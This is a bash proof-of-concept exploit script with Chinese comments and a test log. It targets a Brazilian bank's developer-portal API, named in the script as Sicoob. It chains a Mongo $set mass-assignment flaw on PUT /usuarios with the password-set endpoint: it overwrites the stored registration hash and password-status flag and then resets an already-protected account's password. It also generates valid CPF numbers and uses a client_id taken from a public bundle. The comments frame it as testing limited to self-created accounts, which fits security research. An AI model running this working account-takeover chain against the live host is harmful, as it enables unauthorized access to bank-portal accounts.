#!/usr/bin/env bash
# Sicoob 开发者门户 v2: PUT /portal-developers/v2/usuarios 存在 Mongo $set 注入式 mass assignment
#   1) 先证明「已设密状态门」是假门：isSenhaCadastrada=true 时设密 400；$set 改 false 后同一请求 200
#   2) 顺带证明 hashCadastroSenha 与 email 非派生（只改 email，hash 不变）
# 全程只操作自建 sec-test 账号；改动真实账号前需书面授权。
set -u
HOST="${1:-https://api.sicoob.com.br}"
P="$HOST/portal-developers/v2"
CID="portal_developer_web"                # 硬编码于 developers.sicoob.com.br 公开 bundle，现拉现用
CURL="curl -sk --noproxy '*' -m 30"
J() { python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('$1',''))" 2>/dev/null; }

CPF="${CPF:-$(python3 - <<'EOF'
# 生成一个 mod-11 校验位合法的 CPF（服务端只校验格式/唯一性）
import random
d=[random.randint(0,9) for _ in range(9)]
for n in (9,10):
    s=sum(d[i]*(n+1-i) for i in range(n)); r=(s*10)%11; d.append(0 if r==10 else r)
print(''.join(map(str,d)))
EOF
)}"
EMAIL="${EMAIL:-sec-test-set-$(date +%s)@example.com}"
SENHA1="${SENHA1:-Xx123456!Aa1}"
SENHA2="${SENHA2:-Yy654321!Bb2}"

echo "=== 0) 匿名建号（拿到 _id / hashCadastroSenha / isSenhaCadastrada=false）==="
REG=$($CURL -X POST "$P/usuarios" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"nome\":\"SEC TEST SET\",\"cpf\":\"$CPF\",\"telefone\":\"11999990000\",\"tipo\":\"FISICA\",\"email\":\"$EMAIL\"}")
echo "$REG" | head -c 600; echo
ID=$(printf '%s' "$REG" | J _id); HASH=$(printf '%s' "$REG" | J hashCadastroSenha)
[ -z "$ID" ] && { echo "[!] 建号失败，检查 client_id"; exit 1; }
echo "id=$ID hash=$HASH cpf=$CPF"

echo "=== 1) 先给账号设密，制造 isSenhaCadastrada=true（用零身份校验的设密接口）==="
$CURL -w ' [%{http_code}]\n' -X PUT "$P/autenticacoes/senhas" \
  -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"id\":\"$ID\",\"hashCadastroSenha\":\"$HASH\",\"email\":\"$EMAIL\",\"cpf\":\"$CPF\",\"senha\":\"$SENHA1\"}"
TOK=$($CURL -X POST "$P/autenticacoes/logins" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"senha\":\"$SENHA1\"}" | J token)
[ -z "$TOK" ] && { echo "[!] 未拿到 JWT"; exit 1; }
echo "JWT=${TOK:0:24}...<redacted>"

echo "=== 2) 门存在：已设密账号直接改密 → 400 ==="
$CURL -w ' [%{http_code}]\n' -X PUT "$P/autenticacoes/senhas" \
  -H "client_id: $CID" -H "x-sicoob-portal-developers: $TOK" -H 'Content-Type: application/json' \
  -d "{\"id\":\"$ID\",\"hashCadastroSenha\":\"$HASH\",\"email\":\"$EMAIL\",\"cpf\":\"$CPF\",\"senha\":\"$SENHA2\"}"
# 期望 400 {"error":"Não foi possível encontrar o usuário com as informações especificadas"}

echo "=== 3) 核心：PUT /usuarios 的 $set 可写服务端字段（hash / 状态 / email / observacoes）==="
NEWHASH="11111111-1111-4111-8111-111111111111"
$CURL -w '\n[%{http_code} %{size_download}]\n' -X PUT "$P/usuarios" \
  -H "client_id: $CID" -H "x-sicoob-portal-developers: $TOK" -H 'Content-Type: application/json' \
  -d "{\"\$set\":{\"hashCadastroSenha\":\"$NEWHASH\",\"isSenhaCadastrada\":false,\"email\":\"${EMAIL%.*}x@example.com\",\"observacoes\":\"set-probe\"}}"
# 判据：200，回显 hashCadastroSenha=$NEWHASH、isSenhaCadastrada=false、email=新地址、observacoes=set-probe

echo "=== 4) 复读证明落库 ==="
$CURL "$P/usuarios" -H "client_id: $CID" -H "x-sicoob-portal-developers: $TOK" | head -c 700; echo

echo "=== 5) 门被绕过：用 $set 写入的四元组改密 → 200，并用新口令登录 ==="
NEWEMAIL="${EMAIL%.*}x@example.com"
$CURL -w ' [%{http_code}]\n' -X PUT "$P/autenticacoes/senhas" \
  -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"id\":\"$ID\",\"hashCadastroSenha\":\"$NEWHASH\",\"email\":\"$NEWEMAIL\",\"cpf\":\"$CPF\",\"senha\":\"$SENHA2\"}"
$CURL -X POST "$P/autenticacoes/logins" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$NEWEMAIL\",\"senha\":\"$SENHA2\"}" | head -c 160; echo

echo "=== 6) 非派生判据：只改 email、不动 hash，回显 hash 仍是旧值 ==="
# 换个已恢复的 hash 描述：任选一次只含 email 的 $set，随后 GET 比对 hashCadastroSenha 未变
# 实测（2026-11-14）: 改 email 前后 hash 均为同一 UUID → 改邮箱不会轮换 hash → 四元组不会因换邮箱失效

echo "=== 7) 无 JWT 对照（说明本接口只有认证、无字段级授权）==="
$CURL -w ' [%{http_code}]\n' -X PUT "$P/usuarios" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d '{"$set":{"observacoes":"x"}}'
# 期望 401 {"error":"JsonWebTokenError"}

# ---------------------------------------------------------------------------
# 【实测记录 2026-11-14 05:19–05:21 UTC | task#35 / finding_id=1545】
# 账号 A _id=6af7d75473eec0ad1170fb54（自建），cpf 已脱敏。
#  ma_read.json   : isSenhaCadastrada=true, hashCadastroSenha=f1796e83-…, email=旧
#  随后 PUT /autenticacoes/senhas 旧四元组 + tokenA → 400「Não foi possível encontrar o usuário…」  ← 状态门
#  priv_read.json : 经 $set 后 hashCadastroSenha=""、isSenhaCadastrada=false（同一条记录，email/hash 均被改）
#  随后 PUT /autenticacoes/senhas {hash:""} → 200 {"mensagem":"O cadastro da senha foi realizado com sucesso."}
#  hijack_login   : 新口令 POST /autenticacoes/logins → 200 {"token":"eyJ…"}  ← 门被绕过，已设密账号被重置
#  sec.body       : $set{hash=7c1e5a90-1111-4aaa-9bbb-3c2d4e5f6a7b, isSenhaCadastrada=false,
#                          email=新地址, observacoes=converted} → 200/592B，三字段原样回显
#  无 JWT PUT /usuarios → 401 {"error":"JsonWebTokenError"}（说明不是未授权写，而是「认证后无字段白名单」）
# 原始产物（已脱敏引用）：/opt/artex/data/tasks/35/iPLAN2/{sec.body,ma_read.json,priv_read.json,hijack_put.json,hijack_login.json}
# ---------------------------------------------------------------------------